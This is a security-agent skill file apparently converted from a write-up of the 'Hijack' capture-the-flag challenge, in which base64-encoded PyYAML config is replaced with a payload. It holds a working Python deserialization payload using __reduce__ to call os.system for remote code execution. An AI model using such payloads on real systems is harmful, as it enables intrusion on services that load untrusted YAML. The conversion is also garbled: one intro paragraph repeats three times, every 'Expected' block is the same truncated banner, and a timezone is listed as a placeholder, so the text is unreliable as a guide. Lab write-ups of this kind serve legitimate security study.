---
id: challenge-hijack-1b4c81
name: Hijack
description: Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆
category: misc
triggers: [hijack, encoding, cyber apocalypse 2023]
tools: [netcat, python]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: siunam321-ctf-writeups-1510939a7653
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Hijack

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-1510939a7653.json` (`TECH-FA2B39879BA6563E`)
**Source validation:** `imported`

## When to use

- Hijack
- encoding
- Cyber Apocalypse 2023

## Steps

### 1. Find the flag

In this challenge, we can nc to the instance machine: In here, we can "Create config" and "Load config". Create config: Based on my experience, the last 2 characters are =, which is a base64 encoded string. Also, the output said: "*Serialized* config" Let's try to base64 decode that: Again, based on my experience, the decoded string is a *Python's YAML library's serialized data*. According to HackTricks, we can gain RCE (Remote Code Execution) on the instance machine! With that said, let's copy

```bash
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Misc/Hijack)-[2023.03.19|17:36:21(HKT)]
└> echo 'ISFweXRob24vb2JqZWN0Ol9fbWFpbl9fLkNvbmZpZyB7SVJfc3BlY3Ryb21ldGVyX3RlbXA6ICc0MjAnLCBhdXRvX2NhbGlicmF0aW9uOiAnT04nLAogIHByb3B1bHNpb25fdGVtcDogJzY5Jywgc29sYXJfYXJyYXlfdGVtcDogJzk2JywgdW5pdHM6IEZ9Cg==' | base64 -d
!!python/object:__main__.Config {IR_spectrometer_temp: '420', auto_calibration: 'ON', propulsion_temp: '69', solar_array_temp: '96', units: F}
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Misc/Hijack)-[2023.03.19|17:37:31(HKT)] └> nc {target_ip} 31087 [1] Create config [2] Load config [3] Exit > ... [1] Create config [2] Load config [3] Exit > 1 - Creating new config - Temperature units (F/C/K): F Propulsion Components Target Temperature : 69 Solar Array Target Temperature : 96 Infrared Spectrometers Target Temperature : 420 Auto Calibration (ON/OFF) : ON Serialized config: ISFweXRob24vb2JqZWN0Ol9fbWFpbl9fLkNvbmZpZyB7SVJfc3BlY3Ryb21ldG

### 2. Find the flag (command 2)

In this challenge, we can nc to the instance machine: In here, we can "Create config" and "Load config". Create config: Based on my experience, the last 2 characters are =, which is a base64 encoded string. Also, the output said: "*Serialized* config" Let's try to base64 decode that: Again, based on my experience, the decoded string is a *Python's YAML library's serialized data*. According to HackTricks, we can gain RCE (Remote Code Execution) on the instance machine! With that said, let's copy

```python
import yaml
from yaml import UnsafeLoader, FullLoader, Loader
import os
import base64

class Payload(object):
    def __reduce__(self):
        return (os.system,('ls',))

deserialized_data = yaml.dump(Payload()) # serializing data
print(base64.b64encode(deserialized_data.encode('utf-8')).decode())
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Misc/Hijack)-[2023.03.19|17:37:31(HKT)] └> nc {target_ip} 31087 [1] Create config [2] Load config [3] Exit > ... [1] Create config [2] Load config [3] Exit > 1 - Creating new config - Temperature units (F/C/K): F Propulsion Components Target Temperature : 69 Solar Array Target Temperature : 96 Infrared Spectrometers Target Temperature : 420 Auto Calibration (ON/OFF) : ON Serialized config: ISFweXRob24vb2JqZWN0Ol9fbWFpbl9fLkNvbmZpZyB7SVJfc3BlY3Ryb21ldG

### 3. Find the flag (command 3)

In this challenge, we can nc to the instance machine: In here, we can "Create config" and "Load config". Create config: Based on my experience, the last 2 characters are =, which is a base64 encoded string. Also, the output said: "*Serialized* config" Let's try to base64 decode that: Again, based on my experience, the decoded string is a *Python's YAML library's serialized data*. According to HackTricks, we can gain RCE (Remote Code Execution) on the instance machine! With that said, let's copy

```bash
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Misc/Hijack)-[2023.03.19|17:45:27(HKT)]
└> python3 solve.py
ISFweXRob24vb2JqZWN0L2FwcGx5OnBvc2l4LnN5c3RlbQotIGxzCg==
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Misc/Hijack)-[2023.03.19|17:37:31(HKT)] └> nc {target_ip} 31087 [1] Create config [2] Load config [3] Exit > ... [1] Create config [2] Load config [3] Exit > 1 - Creating new config - Temperature units (F/C/K): F Propulsion Components Target Temperature : 69 Solar Array Target Temperature : 96 Infrared Spectrometers Target Temperature : 420 Auto Calibration (ON/OFF) : ON Serialized config: ISFweXRob24vb2JqZWN0Ol9fbWFpbl9fLkNvbmZpZyB7SVJfc3BlY3Ryb21ldG

## Placeholders to review

`HKT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
